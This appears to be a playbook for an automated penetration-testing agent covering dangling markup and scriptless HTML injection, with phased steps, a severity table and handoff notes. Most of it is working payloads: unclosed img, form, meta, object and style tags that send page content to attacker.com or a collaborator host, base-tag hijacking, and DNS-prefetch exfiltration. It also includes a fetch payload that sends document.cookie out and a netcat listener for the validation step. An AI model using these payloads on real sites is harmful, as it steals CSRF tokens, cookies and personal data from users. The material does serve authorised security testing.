# Dangling Markup / Scriptless Injection

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=dangling-markup&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Dangling markup injection exfiltrates sensitive page data (CSRF tokens, user content, emails)
WITHOUT requiring JavaScript execution. It works by injecting an unclosed HTML tag that
"captures" everything after it until the browser finds a matching closure — sending the captured
content to an attacker-controlled server via an image src, form action, or other resource load.

This bypasses CSP `script-src` restrictions entirely because no script runs.

## When to Use

- CSP blocks inline scripts and event handlers but allows image loads
- XSS filter blocks `<script>` and event handlers but not arbitrary tags
- Reflected or stored injection point exists but JS execution is impossible
- Need to exfiltrate CSRF tokens, API keys, or PII visible in page source

## Phase 1 — Identify Injection + CSP Constraints

```bash
# Check if injection point exists (reflects HTML)
curl -s "$TARGET/?q=<b>test</b>" | grep -c "<b>test</b>"

# Check CSP headers
curl -sI "$TARGET" | grep -i "content-security-policy"

# If CSP blocks scripts but allows img-src * or img-src with attacker domain → dangling markup viable
```

## Phase 2 — Dangling Markup Payloads

### Image Tag Capture (most common)
```html
<!-- Inject an unclosed img tag with src pointing to attacker server -->
<img src="https://attacker.com/capture?data=

<!-- Everything after this until the next " or > gets appended to the URL -->
<!-- If the page has: <input type="hidden" name="csrf" value="TOKEN123"> -->
<!-- The browser sends: GET /capture?data=...csrf...value=TOKEN123... to attacker -->
```

### Base Tag Hijack
```html
<!-- Inject a base tag to redirect all relative URLs -->
<base href="https://attacker.com/">

<!-- All subsequent relative resource loads go to attacker's server -->
<!-- Forms with relative action="process" now POST to attacker.com/process -->
```

### Form Action Hijack
```html
<!-- Inject an unclosed form tag -->
<form action="https://attacker.com/steal">

<!-- If the page has a submit button later, the form captures everything between -->
```

### Meta Refresh Exfiltration
```html
<meta http-equiv="refresh" content="0;url=https://attacker.com/steal?

<!-- Page content after this becomes part of the redirect URL -->
```

### Link Tag Prefetch
```html
<!-- Use dns-prefetch or prefetch to exfil via DNS -->
<link rel="dns-prefetch" href="//TOKEN.attacker.com">
```

### Style-based Exfiltration (CSS injection variant)
```html
<style>
@import url("https://attacker.com/steal?

/* Everything until closing */ or end of style block gets captured */
```

### Table/Object Capture
```html
<object data="https://attacker.com/capture?

<!-- Object tag with unclosed data attribute captures subsequent content -->
```

## Phase 3 — Targeted Exfiltration Patterns

### Stealing CSRF Tokens
```html
<!-- If the page has a csrf_token hidden input after the injection point -->
<img src="https://COLLABORATOR/?steal=
<!-- Captures: type="hidden" name="csrf_token" value="abc123... -->
```

### Stealing Form Data
```html
<!-- Inject before a form to capture all its fields -->
<form action="https://attacker.com/steal"><textarea name="capture">
<!-- The textarea captures everything until the page's own </textarea> -->
```

### Stealing Nonces
```html
<!-- If CSP uses nonces and you need to steal the nonce value -->
<img src="https://COLLABORATOR/?nonce=
<!-- If the nonce appears after injection: ...nonce="RANDOM123"... exfiltrated -->
```

## Phase 4 — Bypass Techniques

### When quotes are HTML-encoded
```html
<!-- Use space or newline as attribute delimiter instead -->
<img src=https://attacker.com/steal?data=
<!-- Works because browsers parse unquoted attributes until whitespace -->
```

### When angle brackets are encoded but attributes aren't
```
" onfocus="fetch('https://attacker.com/?d='+document.cookie)" autofocus="
<!-- Not dangling markup per se, but covers cases where tag injection fails -->
```

### DNS-based exfiltration (no outbound HTTP allowed)
```html
<link rel="dns-prefetch" href="//CSRF_TOKEN_VALUE.attacker.com">
<!-- DNS lookups bypass most CSP and firewall rules -->
```

### Iframe sandbox escape
```html
<iframe src="https://attacker.com/capture" name="
<!-- Name attribute captures content, accessible cross-origin in some browsers -->
```

## Phase 5 — Validation

```bash
# 1. Set up listener (Burp Collaborator or netcat)
nc -lvp 8080

# 2. Inject the dangling markup payload
curl -s "$TARGET/?q=%3Cimg%20src%3D%22http%3A%2F%2FATTACKER%3A8080%2F%3Fdata%3D" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem

# 3. Have a victim session visit the page (or use stored injection)
# 4. Check listener for captured data containing CSRF token or sensitive content
```

### Evidence Requirements
- Payload injected through recording proxy
- Collaborator/listener showing captured sensitive data (CSRF token, PII)
- CSP header showing script-src restriction (proves JS-based XSS is blocked)
- Proof that exfiltrated data is usable (e.g., CSRF token used to perform action)

## Severity Classification

| Finding | Severity |
|---|---|
| Exfiltrate CSRF token → perform state-changing action | High |
| Exfiltrate PII / credentials visible in page source | High |
| Exfiltrate admin-only content via stored injection | Critical |
| Base tag hijack redirecting form submissions | High |
| Data capture without sensitive content | Low |

## References

- HackTricks: Dangling Markup - HTML Scriptless Injection
- PortSwigger Research: Dangling markup injection
- Gareth Heyes: Scriptless attacks — stealing the pie without touching the sill
- CSP bypass via dangling markup (various HackerOne reports)

## Handoff

After confirming dangling markup exfiltration:
- If CSRF token stolen → chain with `csrf` to demonstrate state-changing impact
- If PII exfiltrated → chain with `information-disclosure` for severity
- Run `triage-validation` on the combined finding
